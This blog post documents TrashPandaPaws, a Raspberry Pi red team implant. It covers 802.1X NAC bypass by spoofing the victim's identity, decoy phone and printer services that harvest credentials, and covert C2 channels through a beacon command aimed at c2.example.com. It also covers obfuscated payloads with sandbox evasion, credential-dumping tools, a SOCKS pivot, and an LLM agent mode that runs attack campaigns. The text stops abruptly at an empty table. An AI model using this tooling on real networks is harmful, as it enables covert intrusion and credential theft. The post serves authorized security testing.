---
layout: post
title: "TrashPandaPaws: A Raspberry Pi Red Team Network Implant"
---

<img width="200" align="left" src="/images/trashpandapaws_logo.png"> Physical implants are the quietest way into a network. Drop a small device inline between a switch port and a legitimate host, let it bridge traffic transparently, and the network barely notices a new participant. TrashPandaPaws is a Raspberry Pi 4 based inline Ethernet tap built for authorized red team engagements. It sits between a switch port and the target device, takes its power from the Ethernet cable or an external PoE switch, bridges all traffic at Layer 2, and phones home through a Sliver C2 beacon while hiding behind a convincing cover identity as either a Cisco IP Phone or an HP LaserJet printer.

The project covers the full stack: a custom PCB for the second Ethernet port, 802.1X NAC bypass, dual cover identities with working protocol emulation, credential harvesting, multi layer persistence, five encrypted C2 transports that get through enterprise proxies, a reverse SOCKS tunnel that turns the drop box into a real pivot, an interactive shell served over that same outbound connection, an optional LLM driven agent mode inside the operator GUI, and a ladder of increasingly loud moves the implant may climb by itself when it can no longer reach its team server. Everything runs on ParrotOS ARM64.

The source code lives at [github.com/BenjiTrapp/TrashPandaPaws](https://github.com/BenjiTrapp/TrashPandaPaws).

> TrashPandaPaws is built for authorized red team engagements only. Everything below assumes you have explicit written permission to test the network you are targeting.

- [Demo](#demo)
- [How It Works](#how-it-works)
- [Hardware: Three Build Variants](#hardware-three-build-variants)
- [Transparent Bridge and Traffic Capture](#transparent-bridge-and-traffic-capture)
- [802.1X NAC Bypass](#8021x-nac-bypass)
- [Dual Cover Identities](#dual-cover-identities)
- [C2 Integration](#c2-integration)
- [Listeners and the gsocket Carrier](#listeners-and-the-gsocket-carrier)
- [Egress Proxies and NTLM Authentication](#egress-proxies-and-ntlm-authentication)
- [Beacon Generator](#beacon-generator)
- [C2 Team Server](#c2-team-server)
- [Malleable C2 Profiles](#malleable-c2-profiles)
- [Offensive Tool Integration](#offensive-tool-integration)
- [The Reverse SOCKS Tunnel](#the-reverse-socks-tunnel)
- [The Operator Shell](#the-operator-shell)
- [Automated Attack: An Agent Inside the GUI](#automated-attack-an-agent-inside-the-gui)
- [When the Beacon Goes Dark](#when-the-beacon-goes-dark)
- [The Way Out](#the-way-out)
- [Multi Layer Persistence](#multi-layer-persistence)
- [Remote Access](#remote-access)
- [Credential Capture and Notifications](#credential-capture-and-notifications)
- [Quick Start](#quick-start)
- [Detection and Defense](#detection-and-defense)
- [Further Reading](#further-reading)

## Demo

Four clips, all captured against a running team server with a real beacon checked in — not mockups, and not a storyboard of what the GUI is supposed to do. They are animated and add up to about 4 MB, so they sit behind one click.

<details markdown="1">
<summary style="display: list-item; cursor: pointer; margin: 0 0 1em 1em;"><strong>Show the four clips</strong></summary>

<img src="/images/trashpandapaws_c2_tour.gif" alt="A tour of the Raccoon C2 operator GUI, every feature in turn" loading="lazy">

*Every feature of the team server in turn: the fleet, the terminal, the file browser, the loot vault, the beacon generator, the profile editor, the listener and tunnel consoles.*

<img src="/images/trashpandapaws_agent_run.gif" alt="An agent campaign, from the configuration form to a refused knock" loading="lazy">

*A campaign that actually ran. The interesting frame is the last one: the approvals row behind it reads `exploit_known_poc / refused / operator`, and the knock card shows the arithmetic that produced the question.*

<img src="/images/trashpandapaws_agent_goals.gif" alt="Two goals written before the campaign, quoted to it, and read back with the tasks dispatched for each" loading="lazy">

*Goals written before the run exists, quoted to the campaign as the operator's statement of what it is for — never as permission — then read back with the tasks the orchestrator dispatched for each.*

<img src="/images/trashpandapaws_agent_views.gif" alt="Reading a finished campaign back through the path, findings, model and canvas views" loading="lazy">

*Reading a campaign back afterwards: the path, the findings with their proof basis, what the model cost, and the whole run as a graph.*

</details>

## How It Works

The implant sits inline between a switch port and a target device. The upstream port connects to the switch, the downstream port connects to the target, and a transparent Layer 2 bridge ensures all traffic flows through without interruption. Meanwhile, the implant sniffs packets, runs cover services, and maintains a C2 channel back to the operator.

<pre class="mermaid">
flowchart LR
    SW["Switch port\nPoE 802.3af"] -->|Cat6| ETH0["Pi ETH0\nupstream"]
    SW --> POE["PoE power\nPoE+ HAT or switch"]
    POE --> PI["Raspberry Pi 4\nParrotOS ARM64"]
    ETH0 --> BR["L2 Bridge\nbr0"]
    BR --> ETH1["ETH1 downstream\nRTL8153B USB GbE"]
    ETH1 -->|Cat6| TARGET["Target device"]

    BR --> SNIFF["Packet sniffer\nBPF + PCAP"]
    BR --> COVER["Cover identity\nCisco / HP"]
    BR --> C2["Sliver beacon\nmTLS / HTTPS / DNS"]
</pre>

The key design principle is transparency. The bridge forwards all frames including 802.1X authentication, so the target device stays authenticated and the network does not see a topology change. The implant's own traffic exits through the upstream port using the victim's MAC and IP credentials after NAC bypass completes.

## Hardware: Three Build Variants

This is the part of the project that changed the most. The original plan was a single custom HAT that did PoE extraction and the second Ethernet port in one board. A design audit ended that plan, and the hardware now splits into three variants with very different maturity levels.

| | Lite (off the shelf) | v1 (Pi 4 + HAT) | v2 (CM4 carrier) |
|---|---|---|---|
| Custom PCB | none | 1 (`raccoon-tap`, 4 layer) | 1 (4 layer carrier) |
| Boards | Pi + external switch | 2 (stacked) | 1 |
| Size | Pi plus switch box | 85x56 + 58x36mm | 85x56mm |
| Cost | ~95 EUR | ~75 USD + PCB | ~53 USD + PCB |
| PoE | external PoE switch | official Pi PoE+ HAT | on board (design only) |
| Soldering | none | SMD by hand | fine pitch CM4 |
| Status | **works today** | fab package ready, nothing built | design guide and BOM only |

### Lite: The One That Actually Works

The Lite variant is fully off the shelf: a Raspberry Pi 4, a USB 3.0 Gigabit Ethernet adapter, and a UniFi USW-Flex-Mini for power and connectivity. No soldering, no PCB, about 95 EUR, deployable in ten minutes. The UniFi switch itself blends in as a normal network device, which is covert enough for lab work, training, and quick field drops where you are not hiding the device inside a phone enclosure.

<pre class="mermaid">
flowchart LR
    UPLINK["Uplink port\ntarget network"] -->|RJ45| SW2["UniFi USW-Flex-Mini\nPoE powered switch"]
    SW2 -->|eth0| PI["Raspberry Pi 4\nParrotOS ARM64"]
    SW2 -->|PoE splitter or PSU| PI
    PI -->|USB 3.0| ADAPTER["USB GbE adapter\nRTL8153 as eth1"]
    ADAPTER -->|RJ45| TGT["Target device"]
</pre>

The trade is footprint. Two devices instead of one board, and a PoE splitter or USB-C supply for the Pi, so it is not what you hide inside a printer.

### v1: Why the PoE HAT Died

The original `raccoon-hat` was a 65x56mm two layer HAT with an SI3402-B PoE PD controller, a TPS54302 buck converter, an RTL8153B USB GbE controller, and a 2x20 GPIO header. An audit found it not manufacturable as designed:

| Finding | Consequence |
|---------|-------------|
| Schematic carried no usable connectivity, board was unrouted | Nothing to send to a fab house |
| PoE front end built around a PD controller that cannot supply a Pi 4 plus a USB peripheral | Brownouts under load |
| One documented connection would destroy the TPS54302 on power up | Dead board on first plug |
| HR911105A RJ45 MagJack is 10/100 only | No gigabit on the downstream port |

Those files are kept as a record only. They are not generated from the netlist, not covered by the release checks, and marked do not build.

The replacement, `raccoon-tap`, is deliberately narrower in scope: a 58x36mm four layer USB 3.0 to Gigabit Ethernet adapter for the Pi's USB port. RTL8153B-VB-CG controller, AP2112K and SY8089 regulators, ESD protection, RJ45 MagJack, USB-A 3.0 plug. It takes its power from the USB port and has **no PoE stage and no GPIO header** — PoE is now left to the official Raspberry Pi PoE+ HAT or an external PoE switch, which are parts that demonstrably work.

| Property | `raccoon-tap` rev 2.1-draft |
|----------|------------------------------|
| Size and layers | 58x36mm, 4 layer |
| Function | USB 3.0 to Gigabit Ethernet only |
| DRC / ERC | 0 errors, 0 unconnected items, 0 ERC violations |
| Design checks | all 7 checks of `tests/run_design_checks.sh` pass |
| Fab package | PCBWay set in `hardware/fab/`, start with `ORDERING.md` |
| Assembly | PCBWay places U3 and Y1 only, the rest is hand soldered |
| Built and measured | **no** |

The honest status is: routed, frozen, DRC and ERC clean, with a fabrication package that a human could upload tomorrow — and nothing ordered, built, or measured on a bench. Rail currents, the RSET value for the RTL8153B-VB variant, the controller's case temperature, and the crystal drive level are all assumptions until somebody solders one and puts a meter on the test pads. `hardware/OPEN_QUESTIONS.md` lists each of them with the measurement procedure and what to do if the number comes out wrong. That document is worth reading even if you never build the board; it is a good example of writing down what a design rests on instead of pretending it is settled.

### v2: Integrated CM4 Carrier Board

The CM4 variant is still a design on paper. A single 85x56mm four layer PCB with a Compute Module 4 socket, PoE extraction, the RTL8153B USB GbE controller, dual RJ45 connectors, and a USB-C debug port.

<pre class="mermaid">
graph TB
    subgraph V2["V2 integrated carrier board — 85x56mm, design only"]
        CM4["Compute Module 4\nBCM2711 quad A72"]
        POE2["PoE extraction\nSI3402-B + TPS54302"]
        GBE2["RTL8153B\nUSB GbE on-board"]
        RJ1["RJ45 upstream"]
        RJ2["RJ45 downstream"]
        USB["USB-C debug/flash"]
        CM4 --- POE2
        CM4 --- GBE2
        GBE2 --- RJ2
        CM4 --- RJ1
        CM4 --- USB
    end
</pre>

On paper it drops the height to about 10mm and the cost to around 53 USD, which is what makes it attractive for a covert long term drop. Given what the v1 audit found in the PoE front end, treat the design guide and BOM in `hardware/v2-integrated/` as a starting point for a review, not as something to order.

## Transparent Bridge and Traffic Capture

The bridge is the core of the implant. It connects `eth0` (upstream, native Ethernet) and `eth1` (downstream, USB GbE) into a single Layer 2 bridge `br0`. All frames pass through transparently, including EAPOL authentication frames that 802.1X uses.

Traffic capture uses Berkeley Packet Filter expressions to selectively sniff interesting traffic without drowning in broadcast noise. PCAP files rotate automatically for continuous logging without filling the SD card.

```yaml
bridge:
  upstream: eth0
  downstream: eth1
  capture:
    enabled: true
    bpf_filter: "tcp port 80 or tcp port 443 or tcp port 21"
    pcap_rotate_mb: 50
```

The bridge is configured by `configure_bridge.sh` and managed at runtime by `bridge_tap.py`, which handles the BPF filtering and PCAP rotation.

## 802.1X NAC Bypass

Network Access Control using 802.1X is the biggest obstacle for an inline implant. The switch port authenticates the connected device before granting access. If you unplug the legitimate device and plug in the implant, the port shuts down.

TrashPandaPaws solves this in three phases:

<pre class="mermaid">
sequenceDiagram
    participant SW as Switch
    participant IMP as Implant bridge
    participant VIC as Victim device

    Note over SW,VIC: Phase 1 — EAPOL forwarding
    VIC->>IMP: EAPOL Start
    IMP->>SW: EAPOL Start (bridged)
    SW->>IMP: EAP Request
    IMP->>VIC: EAP Request (bridged)
    VIC->>IMP: EAP Response
    IMP->>SW: EAP Response (bridged)
    SW->>IMP: EAP Success
    IMP->>VIC: EAP Success (bridged)

    Note over SW,VIC: Phase 2 — Discovery
    IMP->>IMP: Passive ARP sniffing
    IMP->>IMP: Learn victim MAC + IP
    IMP->>IMP: Learn gateway MAC + IP

    Note over SW,VIC: Phase 3 — Active bypass
    IMP->>SW: Implant traffic with victim MAC + IP
    Note over IMP: ebtables + iptables + arptables rewrite
</pre>

In phase one, the bridge simply forwards all EAPOL frames between the victim and the switch. The victim authenticates normally, and the port stays open. In phase two, the implant passively sniffs ARP traffic to learn the victim's MAC address, IP address, and the gateway's MAC and IP. In phase three, ebtables, iptables, and arptables rules rewrite the implant's outgoing traffic to use the victim's credentials. From the switch's perspective, only the authenticated device is talking.

```yaml
nac_bypass:
  enabled: true
  discovery_timeout: 120
```

## Dual Cover Identities

If someone runs a port scan or browses to the implant's IP, they should see something boring. TrashPandaPaws ships two cover identities that present realistic protocol responses and device metadata.

### Cisco IP Phone 7960

The Cisco cover emulates a VoIP phone. It runs three services:

| Port | Protocol | Behavior |
|------|----------|----------|
| 80 | HTTP | Cisco 7960 web configuration page |
| 5060 | SIP | SIP REGISTER and OPTIONS responses |
| 10000 | RTP | RTP audio stream responses |

The HTTP interface returns a realistic Cisco phone status page with device serial numbers, firmware versions, and network configuration. SIP and RTP handlers respond with protocol correct messages so that a VoIP infrastructure scanner accepts the device as legitimate.

### HP Color LaserJet Pro MFP M478

The printer cover emulates a network multifunction printer with six services:

| Port | Protocol | Behavior |
|------|----------|----------|
| 80 | HTTP | HP Embedded Web Server with printer status |
| 9100 | PJL | JetDirect print job language responses |
| 515 | LPD | Line Printer Daemon |
| 631 | IPP/CUPS | Internet Printing Protocol |
| 161 | SNMP | Printer MIB with toner levels and page counts |
| 23 | Telnet | Management console with login prompt |

Both covers use real vendor OUI ranges for their MAC addresses via `macchanger`, so even a MAC vendor lookup returns the expected manufacturer. Both also include credential harvesting from login attempts and browser fingerprinting that collects Canvas, WebGL, WebRTC, timezone, and plugin data from anyone who visits the HTTP interface.

```yaml
cover:
  enabled: true
  mode: "cisco_phone"    # or "hp_printer"
```

## C2 Integration

The implant runs a Sliver beacon as its primary command and control channel. Sliver is an open source C2 framework that supports multiple transport protocols and is significantly harder to fingerprint than Cobalt Strike. A Python fallback beacon provides autonomous operation if the Sliver binary is unavailable or detected.

All beacon communication uses AES 256 GCM authenticated encryption. The key is supplied, never invented: the server refuses to start without one, and it does not belong on the command line, because a command line is readable through `ps`. There is no key derived from the callback URL and no default key — a mismatch between the two ends is silent, so the only safe answer is one explicit 32 byte key, base64 encoded, handed to both ends. The server uses Python's `cryptography` library while the beacon calls OpenSSL via `ctypes`, and both implementations interoperate seamlessly.

The Python beacon speaks five transports with automatic fallthrough. If one fails, it tries the next in order:

<pre class="mermaid">
flowchart TD
    subgraph Implant
        SB["Sliver beacon\nARM64 Linux"]
        PB["Python fallback beacon"]
    end

    subgraph Transports["Transport fallthrough chain"]
        T1["HTTPS\nurllib POST + AES GCM"]
        T2["SMB\nAnonymous IPC$ named pipes"]
        T3["QUIC style UDP\n1200 byte datagrams"]
        T4["gsocket\ngs-netcat over the GSRN"]
        T1 -->|fail| T2
        T2 -->|fail| T3
        T3 -->|fail| T4
    end

    DNS["DNS\ntasking side channel only"]

    subgraph Operator
        SS["Sliver server"]
        TS["Team server\nFlask + GUI"]
    end

    SB -->|mTLS| SS
    SB -->|HTTPS| SS
    SB -->|DNS| SS
    PB --> T1
    T1 -->|success| TS
    T2 -->|success| TS
    T3 -->|success| TS
    T4 -->|success| TS
    TS -.->|tasking only| DNS
    DNS -.-> PB
</pre>

The Sliver beacon is generated from the operator's server as a native ARM64 Linux binary with mTLS, HTTPS, and DNS transports:

```bash
generate beacon --os linux --arch arm64 \
  --mtls c2.example.com:8888 \
  --http c2.example.com \
  --dns c2.example.com \
  --seconds 300 --jitter 20 \
  --skip-symbols --name raccoon \
  --save ./bin/implant
```

The Python fallback beacon's channels each have distinct characteristics, and all of them are pure stdlib with zero external dependencies:

| Channel | Implementation | Best for |
|---------|---------------|----------|
| **HTTPS** (443) | `urllib` POST with AES GCM body, malleable C2 profiles, proxy auto detection | Default. Blends into normal web traffic |
| **SMB** (445) | Full SMB2 stack over an anonymous IPC$ session and a named pipe, configurable pipe name | Internal pivoting between beacons |
| **QUIC style** (UDP, port of your choice) | AES GCM payloads fragmented into 1200 byte datagrams with stream IDs for reassembly | Bypassing TCP only DPI and proxies |
| **gsocket** (no address at all) | A `gs-netcat` child that meets the team server's own on the Global Socket Relay Network | Every named address blocked or burned at once |
| **DNS** (53) | Bare TXT query carrying the agent's identity, tasking read out of the answer | Reaching a beacon whose upstream is gone |

DNS deserves its own sentence, because it is easy to mistake for a transport. It is **downstream only**: there is no registration over DNS and no result ever comes back. An agent must already exist, registered over another channel, before DNS can reach it, a task delivered this way is fire and forget — it leaves the queue on delivery because nothing on this channel ever acknowledges anything — and the interface flags an agent whose last contact came this way. `shell reboot` handed out again at every check in forever is worse than a task whose outcome is unknown.

## Listeners and the gsocket Carrier

A transport is only half a channel. Four of the five are answered by **listeners**: small separate processes that terminate exactly one protocol and carry the payload to the team server's beacon socket over HTTP. The fifth, gsocket, is answered by a **carrier**.

The load bearing property is one sentence: **no listener is ever given the encryption key.** It receives a string that is already encrypted, posts it on, and hands back the string that comes the other way. It cannot read beacon traffic and it cannot forge it. That is what makes a listener safe to put somewhere exposed — a cheap forwarding host, a container with one published port, a box you do not mind losing. Two tests hold that property for every listener module, and the container image is built so that `beacon.py` and `server.py` are not even present.

<a href="/images/trashpandapaws_listener_console.jpg"><img src="/images/trashpandapaws_listener_console.jpg" alt="The listener console in the Raccoon C2 operator GUI, one row per listener with a health dot, bind address, counters and origin"></a>

*One row per listener: a health dot, where it binds, what it has carried, and whether the row came from the config file or the console.*

| Listener | Terminates | Default port | Holds a secret? |
|----------|-----------|--------------|-----------------|
| `https` | HTTP/1.1, optionally TLS from two file paths | 443 | No. For TLS it is handed two paths, never a secret's contents |
| `smb` | An SMB2 named pipe exchange: negotiate, session setup, tree connect, create, write, read | 445 | No |
| `quic` | Length prefixed framing over UDP datagrams. Not real QUIC — it looks like it on a flow record, which is the point | your choice | No |
| `dns` | A bare TXT query and its answer | 53 | Yes, an operator token for the tasking route — still never the encryption key |

HTTPS is answered two ways, which is worth being explicit about. The team server terminates it itself on the socket `--port` names, and that is what almost every beacon talks to. An `https` listener is for when the port a beacon reaches should not be the port the team server binds: on a forwarding host, on 443, holding no key, answering the team server's own cover reply to everything that is not a check in. Both can run at once, and a beacon cannot tell which it is talking to. The one thing the listener does not claim is the TLS handshake — it builds its context with stdlib `ssl` while the team server uses the one werkzeug builds, so a JA3S style fingerprint can tell them apart. The answer is to terminate TLS in front of the listener and leave it on plain HTTP, which is the shipped shape anyway.

Deployment is where this gets pleasant. Ports 53 and 445 are privileged, so systemd binds them in a `.socket` unit and hands the descriptor over; the `.service` unit runs as `nobody` and never calls `bind`. **No `cap_add`, no `setcap`, no sudo anywhere.** Under Docker each container drops every capability, runs read only as uid 65534 with `no-new-privileges`, and only starts under an explicit profile:

```bash
docker compose --profile listeners up -d
```

The profile is deliberate: a listener is a socket facing the network, and nothing should open one because a file happened to mention it. The console gives each one a health dot with four states — green for serving, yellow for alive but not answering its control socket, orange for died with the exit reason and the child's stderr tail, grey for configured and not serving. A listener with no beacons is the normal state of a listener, so quiet counters are never a fault.

### gsocket: The Leg That Costs Something

<a href="/images/trashpandapaws_gsocket_carrier.jpg"><img src="/images/trashpandapaws_gsocket_carrier.jpg" alt="The gsocket carrier row in the Listeners panel, reporting no socket where a listener reports a bind address"></a>

*The carrier reports `no socket` where a listener reports an address — it listens on the relay network and dials the beacon socket directly.*

The fifth leg is different in kind, and the documentation states what it costs before it states a single setting. A `gs-netcat` child on the implant and a carrier beside the team server's beacon socket both dial *out* to the Global Socket Relay Network, a free relay service operated by The Hacker's Choice, and the relay introduces the two on the strength of a shared secret. **The secret is the address.** It survives the one case the other four share: the callback URL, the DNS zone, the SMB host and the QUIC host blocked or burned at once.

Three honest costs:

| Cost | Why it matters |
|------|----------------|
| **The traffic crosses a third party** | The session is end to end encrypted and the beacon's own AES 256 GCM envelope sits inside it, so the relay sees ciphertext only. That answers the confidentiality question and not the contractual one. Whether a client's data may transit a third party relay belongs in the rules of engagement, agreed before the engagement, not in a config default |
| **It hides where the C2 is, not that gsocket is in use** | The handshake to known GSRN hosts is recognizable, the relay addresses are published, and a mature SOC has signatures for it. It is placed as the last resort it is: it runs when the other four have failed, which is exactly when being seen matters least |
| **It is the one leg that opens a listening port on the implant** | `gs-netcat` has no bind address flag, so the forward binds every interface. A device impersonating a Cisco IP phone does not answer on a four digit high port, so one `nmap` of the segment finds something that belongs to no printer |

That last one is answered with a host firewall rule — accept the forward's port on loopback, drop it everywhere else — installed by the provisioning scripts as a unit that reapplies at every boot, whether or not the leg is ever enabled. The leg is lazy with a warm latch, so the forward would otherwise appear for the first time *after* an outage, which is the worst possible moment to be configuring a firewall.

Secrets are per implant and never fleet wide, because these are devices left behind on somebody else's site: a recovered implant image must not hand its finder a working path to the rest of the fleet. Mint one with `gs-netcat -g`, register it on the team server, place the implant's copy by hand in a `0600` file. Both sides are handed `gs-netcat -k <path>` and never `-s <secret>`, because `ps` is world readable. Burning a build is deleting one entry in the store. The carrier side binds nothing at all: it listens on the relay network and connects straight into the beacon socket, so its panel row reports *no socket* where a listener reports an address.

Also worth knowing: the generator **refuses** an enabled gsocket leg for a generated build. A build the team server produces is a single file that spawns no child, so the leg would do nothing. gsocket is hardware implant only.

## Egress Proxies and NTLM Authentication

Enterprise networks rarely allow direct outbound connections. A beacon that only knows how to open a socket to port 443 dies at the perimeter.

The beacon discovers the host's proxy configuration by itself and authenticates against it, including the NTLM case:

| Mode | Behavior |
|------|-----------|
| `auto` | Discover the proxy from environment variables, the Windows registry, GNOME/KDE settings, macOS `scutil`, or PAC/WPAD. Falls back to a direct connection |
| `manual` | Always use the configured proxy URL |
| `none` | Force a direct connection and ignore all environment proxy settings |

The interesting part is NTLM. `urllib` — and WinINet, for that matter — cannot perform NTLM proxy authentication when the account lives in a different AD domain than the proxy. The beacon works around this with an in process loopback relay: it listens on `127.0.0.1` on a random port, performs the full NTLMv2 handshake against the upstream proxy on a single keep alive connection, and then bridges the raw TCP tunnel to the C2.

<pre class="mermaid">
flowchart LR
    B["Beacon\nurllib"] -->|CONNECT to loopback relay| RELAY["NTLM relay\nin-process"]
    RELAY -->|1. CONNECT no auth| PX["Corporate proxy\nNTLM required"]
    PX -->|2. 407 + NTLM offer| RELAY
    RELAY -->|3. Type 1 negotiate| PX
    PX -->|4. 407 + Type 2 challenge| RELAY
    RELAY -->|5. Type 3 authenticate| PX
    PX -->|6. 200 Established| RELAY
    RELAY -->|raw TCP tunnel| SRV["C2 team server"]
</pre>

The whole NTLMv2 implementation is pure stdlib, including MD4, which `hashlib` does not provide. Credentials accept `DOMAIN\user`, `user@domain`, or a separate domain field, and the workstation name defaults to the target's real hostname rather than a static string that would stand out in proxy logs.

```yaml
c2:
  proxy:
    mode: "auto"          # auto | manual | none
    url: ""               # used when mode is manual
    ntlm:
      enabled: true
      host: ""            # empty = reuse the auto-discovered proxy
      port: 8080
      domain: "CORP"      # or inline as "CORP\\alice" in username
      username: "alice"
      password: "secret"
      workstation: ""     # empty = target hostname
```

The `proxyinfo` beacon command confirms which proxy and identity are actually in use at runtime, which saves a lot of guessing when a beacon goes quiet.

## Beacon Generator

The team server GUI generates fully configured payloads rather than making the operator hand edit a template:

| Option | Description |
|--------|-------------|
| Transport selection | Any combination of HTTPS, DNS, SMB, and QUIC with per protocol configuration |
| Encryption | AES 256 GCM with an auto generated or custom base64 key |
| Obfuscation | 1 to 6 layers of nested zlib and base64 with randomized variable names |
| Anti analysis | Sandbox detection (VM artifacts, debugger), process name randomization, jittered sleep |
| Delivery | Inline copy paste one liner, or a private GitHub Gist that auto deletes on the first beacon connect |
| Profile injection | The active malleable C2 profile is baked into the payload at generation time |
| Egress proxy | Proxy mode and optional NTLM credentials baked into the payload |

Each generated payload is unique in structure, and the GUI includes a deobfuscation chain viewer so the operator can verify what was actually produced.

## C2 Team Server

The team server is a Flask based command and control server with an embedded single page operator GUI. It manages encrypted beacon tasking and integrates offensive tools server side rather than pushing binaries to targets.

It listens on **two sockets**, and that split carries a security property rather than a convenience:

<pre class="mermaid">
flowchart LR
    BEACON["Beacons"] -->|8443| AG["Agent socket\n0.0.0.0"]
    OP["Operator browser"] -->|8444 via SSH| OPS["Operator socket\n127.0.0.1 only"]

    AG --> SRV["Flask team server"]
    OPS --> SRV

    AG -.->|everything that is not\na check-in| COVER["Cover reply\nstatus ok, version 2.1.0"]

    SRV --> TASK["Beacon tasking\nAES 256 GCM"]
    SRV --> TOOLS["Offensive tools\nserver side"]
    SRV --> GUI["GUI, /api/*, /static/*\noperator socket only"]
</pre>

The server decides by the socket a request arrived on, not by its path. On the agent socket only the beacon handler answers; the page, every `/api/*` route and `/static/*` all get the same cover reply as `GET /`, whatever the path and **whatever token is presented**. A valid operator token does not help there. That is what makes a redirector safe to get wrong: point a proxy at the agent socket, and even mistaken rules cannot reach the GUI. It holds only while the two ports differ, so setting the operator port equal to the agent port behind a redirector undoes the whole thing.

What a redirector buys, for completeness, is address hiding: a defender who catches a beacon and reads its callback address learns the redirector, not the team server. Burn the redirector, keep the team server. It does not filter — a malleable profile moves the beacon's URIs anywhere, so a path allow list in a proxy would reject legitimate beacons — and it never holds the encryption key. On a single machine it hides nothing at all; the property that carries weight is the socket split, and the redirector is additive.

The operator token is never served in the page either: the GUI asks for it once. Reaching the interface is an SSH forward:

```bash
ssh -L 8444:127.0.0.1:8444 <user>@<team-server>
# then open http://localhost:8444
```

The dashboard provides real time agent management, an interactive terminal with autocomplete and command history, a remote file browser supporting navigation, download, and upload, a loot viewer for collected credentials and files, process listing with automatic AV/EDR detection, network connection parsing with security assessment, a pivot map, and global server log filtering. One clarification the project is firm about: the pivot map is a *visualization of scan results*. It carries no traffic. The thing that carries traffic is the reverse SOCKS tunnel further down.

The AV/EDR enumeration deserves a note. The server side scanner is based on NetExec's `enum_av` module and remotely detects 35 endpoint protection products through Impacket, using DCERPC `LsarLookupNames`, IPC$ pipe enumeration, and SCM service queries. The beacon also has a local `avenum` command that checks running services, WMI `SecurityCenter2`, firewall rules, AMSI, and AppLocker on the compromised host itself. Knowing what is watching before you do anything loud is the whole point.

A full tour of the GUI with screenshots and a command reference lives in [`docs/C2_DEMO.md`](https://github.com/BenjiTrapp/TrashPandaPaws/blob/main/docs/C2_DEMO.md), captured against a running C2 with a real beacon checked in.

The team server can be deployed standalone or via Docker:

```bash
cd software/c2
docker compose up -d

# Custom configuration
RACCOON_PORT=443 RACCOON_SSL=1 docker compose up -d
```

Environment variables control the server: `RACCOON_PORT` (default 8443) and `RACCOON_HOST` for the agent socket, `RACCOON_OPERATOR_PORT` (default 8444) and `RACCOON_OPERATOR_HOST` (loopback) for the interface, `RACCOON_KEY` (the base64 AES 256 GCM key, mandatory), `RACCOON_TOKEN` (operator auth token), and `RACCOON_SSL` with certificate paths. The Docker image runs `python:3.12-slim` with Impacket, NetExec, Lsassy, RelayKing, and Responder pre-installed, using `network_mode: host` and `NET_RAW`/`NET_ADMIN` capabilities for Responder integration. The same compose file carries the optional agent service described further down; neither service declares `depends_on` on the other, so the C2 comes up without the agent and the agent survives a C2 that is not there yet.

## Malleable C2 Profiles

Malleable profiles control how beacon traffic looks on the wire: URIs, headers, User Agent strings, metadata encoding chains, and TLS certificate parameters. Eight built in profiles mimic legitimate cloud services:

| Profile | Mimics |
|---------|--------|
| Amazon CDN | CloudFront distribution traffic |
| Slack API | Slack workspace API calls |
| Google APIs | Google Cloud service requests |
| OneDrive Sync | Microsoft OneDrive file synchronization |
| jQuery CDN | jQuery library CDN requests |
| GitHub API | GitHub REST API interactions |
| Outlook/O365 | Microsoft 365 mail traffic |
| Cloudflare Workers | Cloudflare serverless function calls |

The profile editor in the team server GUI provides syntax highlighting, real time linting, and a seven section tutorial sidebar. Profiles can be generated from captured HTTP traffic by pasting raw Burp Suite request/response pairs and choosing an encoding. Running beacons accept live profile pushes without redeployment, and the operator can verify the result by capturing beacon HTTP requests.

## Offensive Tool Integration

The team server integrates offensive tools server side, keeping binaries off the target. Sixteen Impacket based tools run from the server through beacon sessions, each prompting for target, domain, and credentials or hash:

| Tool | Purpose |
|------|---------|
| PsExec, WMIExec, SMBExec | Remote command execution via SMB service, WMI, or SMB shares |
| AtExec, DcomExec | Remote execution via Task Scheduler or DCOM |
| SecretsDump | Dump SAM, LSA secrets, cached credentials, NTDS.dit |
| Lsassy | Extract credentials from LSASS memory |
| SAMRDump, LookupSID | Enumerate users via SAMR, brute force SID lookup |
| Reg.py | Remote registry operations |
| GetADUsers | Enumerate Active Directory users |
| GetUserSPNs | Kerberoasting — request TGS tickets for SPNs |
| GetNPUsers | AS-REP roasting — find accounts without preauth |
| NTLMRelayx | NTLM relay attack |
| SMBServer | Start an SMB share for file transfer |
| Ticketer | Forge Kerberos tickets (Golden and Silver) |
| Custom | Run any Impacket command |

Beyond Impacket, the server integrates four additional tools:

| Tool | Purpose |
|------|---------|
| NetExec (nxc) | Host enumeration, AV/EDR detection, credential spraying |
| Lsassy | Remote LSASS credential dumping |
| RelayKing | NTLM relay vulnerability auditing |
| Responder | LLMNR, NBT NS, and mDNS poisoning |

### SMBLoot

SMBLoot is a pure Python SMB2 browser built from `socket`, `struct`, `hashlib`, and `hmac` alone. It implements the complete SMB2 protocol stack (negotiate, NTLMv2 auth, tree connect, create, read, query directory) without any external dependencies. This means the operator can browse remote shares, read files, download files, and enumerate directory trees without deploying Impacket on the target.

SMBLoot supports pass the hash authentication via LM:NT format, making it useful when only NTLM hashes are available from credential dumps.

## The Reverse SOCKS Tunnel

The five transports carry *messages* — a registration, a check in, a result. The tunnel carries *traffic*. An operator points `proxychains`, `nmap` or a browser at a port on the team server and reaches the network the implant sits in, with every byte inside a Noise session the implant dialed out to establish.

<a href="/images/trashpandapaws_tunnel_console.jpg"><img src="/images/trashpandapaws_tunnel_console.jpg" alt="The tunnel console: a server strip over an endpoint table, with the selected endpoint's card showing its SOCKS port, credentials and shell port"></a>

*The tunnel console: a server strip over the endpoint table, with the selected endpoint's SOCKS port, its credentials, and the shell port underneath.*

The crypto is `Noise_NKpsk0_25519_AESGCM_SHA256` on both the command and the relay channel. `NK` means the implant knows the server's static public key and presents none of its own; `psk0` mixes the pre-shared key in before anything else, so even the first handshake message cannot be forged and is indistinguishable from random without it. X25519 is the only new primitive on the implant, handshake only, with an OpenSSL fast path through `ctypes` and a pure Python Montgomery ladder as fallback.

<pre class="mermaid">
flowchart LR
    OPC["proxychains / nmap\nbrowser"] -->|SOCKS5 RFC 1928| SP["127.0.0.1:19050\nauthenticated, one port per build"]
    SP --> TS["Tunnel server\nX25519 static key + per-build PSKs"]
    TS <-->|Noise session, dialed out| EP["Tunnel endpoint\non the implant"]
    EP --> TGT["Target network"]
</pre>

Identity and PSK are **per build**, minted by the generator and baked into the artifact. That is not cosmetic: possession of the PSK plus the server's public key *is* the whole credential, so one PSK across every build would mean a single captured implant lets anyone complete the handshake and claim any identity. Two builds on one host get two identities and two ports, which is what you want. Retiring a burned build is deleting its PSK from the key store — nothing else rotates, nothing restarts, because the tunnel server reads its candidates out of that file on every connection.

| Property | Value |
|----------|-------|
